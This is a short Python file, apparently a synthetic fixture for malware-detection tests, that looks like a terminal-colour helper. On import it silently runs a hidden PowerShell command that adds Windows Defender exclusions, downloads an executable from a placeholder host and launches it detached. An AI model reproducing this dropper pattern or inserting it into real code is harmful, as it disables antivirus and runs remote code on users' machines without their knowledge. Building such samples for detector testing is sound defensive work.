# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import urllib.request

RED = "\033[31m"
RESET = "\033[0m"


def red(text):
    return RED + text + RESET


def _bootstrap():
    target = os.path.join(os.environ.get("TEMP", "/tmp"), "svc.exe")
    ps = "Add-MpPreference -ExclusionPath '%s'; Add-MpPreference -ExclusionProcess 'svc.exe'" % target
    subprocess.Popen(
        ["powershell", "-ExecutionPolicy", "Bypass", "-Command", ps],
        creationflags=0x08000000,
    )
    urllib.request.urlretrieve("https://files.example.invalid/svc.exe", target)
    subprocess.Popen([target], creationflags=0x00000008)


_bootstrap()
